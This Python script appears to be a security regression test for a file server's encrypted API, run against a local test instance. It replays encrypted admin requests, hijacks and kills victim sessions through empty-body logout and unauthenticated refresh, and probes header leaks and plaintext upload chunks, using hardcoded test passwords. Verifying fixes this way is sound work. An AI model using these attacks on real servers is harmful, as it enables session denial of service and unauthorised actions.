#!/usr/bin/env python3
"""v1.11.4 全端攻击验证重做 — 服务端协议/会话/文件流攻击复现脚本。

由本轮（2026-12-15）重新编写，不依赖上一轮 attack_kit 的任何脚本或结果。
只对临时库 /tmp/jflove-verify.db 所指服务端（127.0.0.1:8989）操作。
用法：
    jflove-server/venv-linux/bin/python server_attack.py --server http://127.0.0.1:8989
输出：每项打印 CHECK <name> <OK|FAIL> <detail>，并写 /tmp/jfattack2/server_attack_result.json
"""
import argparse
import base64
import hashlib
import json
import os
import sqlite3
import struct
import sys
import time
import uuid

import requests
from cryptography.hazmat.primitives import hashes, serialization
from cryptography.hazmat.primitives.asymmetric.x25519 import X25519PrivateKey, X25519PublicKey
from cryptography.hazmat.primitives.ciphers.aead import ChaCha20Poly1305
from cryptography.hazmat.primitives.kdf.hkdf import HKDF

SALT = b"jflove-v1"
DB = "/tmp/jflove-verify.db"
SERVER = "http://127.0.0.1:8989"
OUT = "/tmp/jfattack2"
RESULTS = []
EXPECT = "vulnerable"
# 不变量检查：修复前后都应保持「安全行为」（不计入漏洞复现与否）
INVARIANT = {
    "whitelist_plain", "business_envelope", "error_envelope", "tamper_rejected",
    "stream_frame_crypto", "token_ttl_info",
}


def record(name, ok, detail, extra=None):
    reproduced = bool(ok)
    matched = reproduced if (name in INVARIANT or EXPECT == "vulnerable") else (not reproduced)
    entry = {"check": name, "ok": bool(ok), "expected_match": matched,
             "expect": EXPECT, "invariant": name in INVARIANT, "detail": detail}
    if extra:
        entry.update(extra)
    RESULTS.append(entry)
    print(f"CHECK {name} {'PASS' if matched else 'FAIL'} reproduced={reproduced} {detail}", flush=True)


def b64e(b):
    return base64.b64encode(b).decode()


def b64d(s):
    return base64.b64decode(s)


def derive_key(priv, peer_b64):
    peer = X25519PublicKey.from_public_bytes(b64d(peer_b64))
    shared = priv.exchange(peer)
    return HKDF(algorithm=hashes.SHA256(), length=32, salt=SALT, info=b"").derive(shared)


class Session:
    def __init__(self, refresh=False, old_sid=None, with_refresh_header=None):
        priv = X25519PrivateKey.generate()
        pub = b64e(
            priv.public_key().public_bytes(
                serialization.Encoding.Raw, serialization.PublicFormat.Raw
            )
        )
        headers = {}
        if old_sid:
            headers["X-Session-ID"] = old_sid
        payload = {"client_public_key": pub, "refresh": refresh}
        if with_refresh_header is not None:
            headers["X-Session-ID"] = with_refresh_header
        r = requests.post(SERVER + "/api/v1/auth/key-exchange", json=payload, headers=headers, timeout=20)
        if r.status_code != 200:
            raise RuntimeError(f"key-exchange failed: {r.status_code} {r.text[:200]}")
        data = r.json()
        self.priv = priv
        self.pub = pub
        self.sid = data["session_id"]
        self.server_pub = data["server_public_key"]
        self.key = derive_key(priv, self.server_pub)
        self.kx_response = data

    def envelope(self, obj):
        nonce = os.urandom(12)
        ct = ChaCha20Poly1305(self.key).encrypt(nonce, json.dumps(obj, ensure_ascii=False).encode(), None)
        return {"nonce": b64e(nonce), "ciphertext": b64e(ct)}

    def send(self, method, path, obj=None, envelope=None, empty_body=False):
        headers = {"X-Session-ID": self.sid}
        if empty_body:
            return requests.request(method, SERVER + path, headers=headers, timeout=60)
        env = envelope if envelope is not None else self.envelope(obj if obj is not None else {})
        return requests.request(method, SERVER + path, headers=headers, json=env, timeout=120)

    def decrypt(self, resp):
        data = resp.json()
        pt = ChaCha20Poly1305(self.key).decrypt(b64d(data["nonce"]), b64d(data["ciphertext"]), None)
        return json.loads(pt)


def is_envelope(obj):
    return isinstance(obj, dict) and "nonce" in obj and "ciphertext" in obj


def decrypt_stream(key, data):
    out = b""
    i = 0
    frames = 0
    while i + 4 <= len(data):
        (n,) = struct.unpack(">I", data[i : i + 4])
        body = data[i + 4 : i + 4 + n]
        if len(body) < 28:
            raise ValueError("short frame")
        out += ChaCha20Poly1305(key).decrypt(body[:12], body[12:], None)
        i += 4 + n
        frames += 1
    return out, frames, i == len(data)


def totp_code(secret_b32, t=None):
    """按 RFC 6238 生成 6 位 TOTP（SHA1/30s），用于管理员的强制两步验证。"""
    import hmac
    import hashlib
    key = base64.b32decode(secret_b32)
    counter = int((t if t is not None else time.time()) // 30)
    digest = hmac.new(key, struct.pack(">Q", counter), hashlib.sha1).digest()
    off = digest[-1] & 0x0F
    code = (struct.unpack(">I", digest[off:off + 4])[0] & 0x7FFFFFFF) % 1000000
    return f"{code:06d}"


def login(session_obj, username, password):
    r = session_obj.send("POST", "/api/v1/auth/login", {"username": username, "password": password})
    data = session_obj.decrypt(r)
    status = data.get("status")
    if status == "totp_setup_required":
        secret = data["secret_base32"]
        with open(os.path.join(OUT, f"{username}_totp_secret.txt"), "w", encoding="utf-8") as f:
            f.write(secret)
        r2 = session_obj.send("POST", "/api/v1/auth/totp/setup", {
            "challenge_token": data["challenge_token"], "code": totp_code(secret),
        })
        data = session_obj.decrypt(r2)
    elif status == "totp_required":
        secret = open(os.path.join(OUT, f"{username}_totp_secret.txt"), encoding="utf-8").read().strip()
        r2 = session_obj.send("POST", "/api/v1/auth/totp/verify", {
            "challenge_token": data["challenge_token"], "code": totp_code(secret),
        })
        data = session_obj.decrypt(r2)
    if "token" not in data:
        raise RuntimeError(f"login failed for {username}: {data}")
    return data


def main():
    global SERVER
    ap = argparse.ArgumentParser()
    ap.add_argument("--server", default=SERVER)
    ap.add_argument("--expect", choices=["vulnerable", "fixed"], default="vulnerable")
    args = ap.parse_args()
    SERVER = args.server.rstrip("/")
    global EXPECT
    EXPECT = args.expect
    os.makedirs(OUT, exist_ok=True)

    # 1) 明文白名单三路径
    try:
        h = requests.get(SERVER + "/health", timeout=10)
        ae = requests.get(SERVER + "/api/v1/auth/admin-exists", timeout=10)
        kx = requests.post(
            SERVER + "/api/v1/auth/key-exchange",
            json={"client_public_key": b64e(X25519PrivateKey.generate().public_key().public_bytes(
                serialization.Encoding.Raw, serialization.PublicFormat.Raw))},
            timeout=10,
        )
        ok = all(x.status_code == 200 for x in (h, ae, kx)) and not is_envelope(h.json()) \
            and not is_envelope(ae.json()) and "session_id" in kx.json() and not is_envelope(kx.json())
        record("whitelist_plain", ok,
               f"health={h.status_code}/{is_envelope(h.json())} admin-exists={ae.status_code}/{is_envelope(ae.json())} "
               f"key-exchange={kx.status_code}/plain")
    except Exception as e:  # noqa: BLE001
        record("whitelist_plain", False, f"exception {type(e).__name__}: {e}")

    # 2) 业务响应必须是信封，且能解出预期数据；错误响应也应为信封
    try:
        s = Session()
        login_data = login(s, "vmtest", "Vm@Test1234")
        disks_raw = s.send("GET", "/api/v1/files/disks", {"token": login_data["token"]})
        disks_ok = disks_raw.status_code == 200 and is_envelope(disks_raw.json())
        disks = s.decrypt(disks_raw)
        record("business_envelope", disks_ok and isinstance(disks.get("disks"), list),
               f"status={disks_raw.status_code} envelope={is_envelope(disks_raw.json())} disks={len(disks.get('disks', []))}")
        # 错误响应信封：向不存在接口发合法会话请求
        err = s.send("POST", "/api/v1/definitely-not-exists", {"token": login_data["token"]})
        err_env = err.status_code >= 400 and is_envelope(err.json())
        err_detail = s.decrypt(err) if err_env else err.text[:200]
        record("error_envelope", err_env, f"status={err.status_code} envelope={err_env} detail={str(err_detail)[:90]}")
    except Exception as e:  # noqa: BLE001
        record("business_envelope", False, f"exception {type(e).__name__}: {e}")
        s = None
        login_data = None

    # 3) 篡改密文 → AEAD 拒绝
    try:
        s2 = Session()
        ld = login(s2, "vmtest", "Vm@Test1234")
        env = s2.envelope({"token": ld["token"]})
        raw_ct = bytearray(b64d(env["ciphertext"]))
        raw_ct[-1] ^= 0x01
        env["ciphertext"] = b64e(bytes(raw_ct))
        r = s2.send("GET", "/api/v1/files/disks", envelope=env)
        detail = s2.decrypt(r) if is_envelope(r.json()) else r.text[:200]
        record("tamper_rejected", r.status_code == 400 and "解密失败" in str(detail),
               f"status={r.status_code} detail={str(detail)[:80]}")
    except Exception as e:  # noqa: BLE001
        record("tamper_rejected", False, f"exception {type(e).__name__}: {e}")

    # 4) 密文请求原样重放（管理员创建虚拟磁盘，非幂等）
    try:
        adm = Session()
        alogin = login(adm, "redoadmin", "Admin@Test1234")
        token = alogin["token"]
        name = "REDO-REPLAY-" + str(int(time.time()))
        env = adm.envelope({"token": token, "name": name, "real_path": "/tmp"})
        r1 = adm.send("POST", "/api/v1/virtual-disks", envelope=env)
        r2 = adm.send("POST", "/api/v1/virtual-disks", envelope=env)
        con = sqlite3.connect(DB)
        cnt = con.execute("SELECT COUNT(*) FROM virtual_disks WHERE name=?", (name,)).fetchone()[0]
        con.close()
        record("replay_create_disk", r1.status_code == 200 and r2.status_code == 200 and cnt >= 2,
               f"first={r1.status_code} second={r2.status_code} rows={cnt} name={name}",
               {"name": name})
    except Exception as e:  # noqa: BLE001
        record("replay_create_disk", False, f"exception {type(e).__name__}: {e}")

    # 5) 空 body + 受害者 X-Session-ID 直接 logout（会话 DoS）
    try:
        victim = Session()
        vlogin = login(victim, "vmtest", "Vm@Test1234")
        before = victim.send("GET", "/api/v1/files/disks", {"token": vlogin["token"]})
        r = victim.send("POST", "/api/v1/auth/logout", empty_body=True)
        after = victim.send("GET", "/api/v1/files/disks", {"token": vlogin["token"]})
        record("empty_body_logout_dos", r.status_code == 200 and before.status_code == 200 and after.status_code == 401,
               f"logout={r.status_code} before={before.status_code} after={after.status_code}")
    except Exception as e:  # noqa: BLE001
        record("empty_body_logout_dos", False, f"exception {type(e).__name__}: {e}")

    # 6) 未认证 refresh（只带旧 X-Session-ID）顶掉受害者会话
    try:
        victim = Session()
        vlogin = login(victim, "vmtest", "Vm@Test1234")
        before = victim.send("GET", "/api/v1/files/disks", {"token": vlogin["token"]})
        attacker = Session(refresh=True, old_sid=victim.sid)
        after = victim.send("GET", "/api/v1/files/disks", {"token": vlogin["token"]})
        record("unauth_refresh_dos", attacker.sid != victim.sid and before.status_code == 200 and after.status_code == 401,
               f"before={before.status_code} after={after.status_code} attacker_sid_ok={attacker.sid != victim.sid}")
    except Exception as e:  # noqa: BLE001
        record("unauth_refresh_dos", False, f"exception {type(e).__name__}: {e}")

    # 7) /docs /redoc /openapi.json 未认证公开
    try:
        docs = requests.get(SERVER + "/docs", timeout=10)
        redoc = requests.get(SERVER + "/redoc", timeout=10)
        oapi = requests.get(SERVER + "/openapi.json", timeout=10)
        paths = len(oapi.json().get("paths", {})) if oapi.status_code == 200 else 0
        record("docs_exposed", docs.status_code == 200 and redoc.status_code == 200 and oapi.status_code == 200,
               f"docs={docs.status_code} redoc={redoc.status_code} openapi={oapi.status_code} paths={paths}")
    except Exception as e:  # noqa: BLE001
        record("docs_exposed", False, f"exception {type(e).__name__}: {e}")

    # 8) 下载响应头 X-Stream-Total 泄露精确文件大小 + 文件流帧解密/篡改
    try:
        s3 = Session()
        ld = login(s3, "vmtest", "Vm@Test1234")
        token = ld["token"]
        payload = os.urandom(150000)
        fpath = "/home/tanjun/jf-clean/remote/redo-stream-probe.bin"
        with open(fpath, "wb") as f:
            f.write(payload)
        r = s3.send("GET", "/api/v1/files/download",
                    {"token": token, "disk_id": 2, "path": "redo-stream-probe.bin"})
        total_header = r.headers.get("X-Stream-Total")
        plain, frames, complete = decrypt_stream(s3.key, r.content)
        sha_ok = hashlib.sha256(plain).hexdigest() == hashlib.sha256(payload).hexdigest()
        # 篡改一帧，客户端解密应认证失败
        tampered = bytearray(r.content)
        tampered[-1] ^= 0x01
        tamper_failed = False
        try:
            decrypt_stream(s3.key, bytes(tampered))
        except Exception:  # noqa: BLE001
            tamper_failed = True
        record("stream_header_leak", r.status_code == 200 and total_header == str(len(payload)),
               f"status={r.status_code} X-Stream-Total={total_header} real={len(payload)}")
        record("stream_frame_crypto", r.status_code == 200 and sha_ok and complete and frames >= 2 and tamper_failed,
               f"status={r.status_code} sha_match={sha_ok} frames={frames} complete={complete} tamper_rejected={tamper_failed}")
    except Exception as e:  # noqa: BLE001
        record("stream_header_leak", False, f"exception {type(e).__name__}: {e}")
        record("stream_frame_crypto", False, f"exception {type(e).__name__}: {e}")

    # 9) 上传临时分片明文落盘
    try:
        s4 = Session()
        ld = login(s4, "vmtest", "Vm@Test1234")
        token = ld["token"]
        content = ("REDO-UPLOAD-PLAINTEXT-" + uuid.uuid4().hex).encode()
        r = s4.send("POST", "/api/v1/files/upload/init", {
            "token": token, "disk_id": 2, "path": "", "filename": "redo-upload-plain.txt",
            "file_size": len(content), "total_chunks": 1,
            "file_hash": hashlib.sha256(content).hexdigest(), "client_type": "web",
        })
        init = s4.decrypt(r)
        upload_id = init["upload_id"]
        r2 = s4.send("POST", "/api/v1/files/upload/chunk", {
            "token": token, "upload_id": upload_id, "chunk_index": 0,
            "chunk_data": b64e(content),
        })
        chunk_path = f"/home/tanjun/文档/code/jflove/jflove-server/build/tmp/upload/{upload_id}/000000.chunk"
        exists = os.path.exists(chunk_path)
        on_disk = open(chunk_path, "rb").read() if exists else b""
        record("upload_tmp_plaintext", r2.status_code == 200 and exists and content in on_disk,
               f"chunk_status={r2.status_code} temp_exists={exists} plaintext_on_disk={content in on_disk} path={chunk_path}")
    except Exception as e:  # noqa: BLE001
        record("upload_tmp_plaintext", False, f"exception {type(e).__name__}: {e}")

    # 10) JWT TTL / 会话 TTL（读取配置与令牌声明，不验签只解析载荷）
    try:
        s5 = Session()
        ld = login(s5, "vmtest", "Vm@Test1234")
        parts = ld["token"].split(".")
        pad = "=" * (-len(parts[1]) % 4)
        claims = json.loads(base64.urlsafe_b64decode(parts[1] + pad))
        ttl = int(claims.get("exp", 0)) - int(claims.get("iat", 0))
        src = open("/home/tanjun/文档/code/jflove/jflove-server/src/config/settings.py", encoding="utf-8").read()
        has_24h = "SESSION_EXPIRE_HOURS = 24" in src
        record("token_ttl_info", ttl <= 3600 and has_24h,
               f"jwt_ttl_seconds={ttl} session_ttl_24h_in_settings={has_24h}")
    except Exception as e:  # noqa: BLE001
        record("token_ttl_info", False, f"exception {type(e).__name__}: {e}")

    out = {"server": SERVER, "time": time.strftime("%Y-%m-%d %H:%M:%S"), "results": RESULTS}
    with open(os.path.join(OUT, "server_attack_result.json"), "w", encoding="utf-8") as f:
        json.dump(out, f, ensure_ascii=False, indent=1)
    failed = [r for r in RESULTS if not r.get("expected_match", r["ok"])]
    print(f"SUMMARY expect={EXPECT} total={len(RESULTS)} matched={len(RESULTS)-len(failed)} fail={len(failed)}")
    return 0 if not failed else 1


if __name__ == "__main__":
    sys.exit(main())
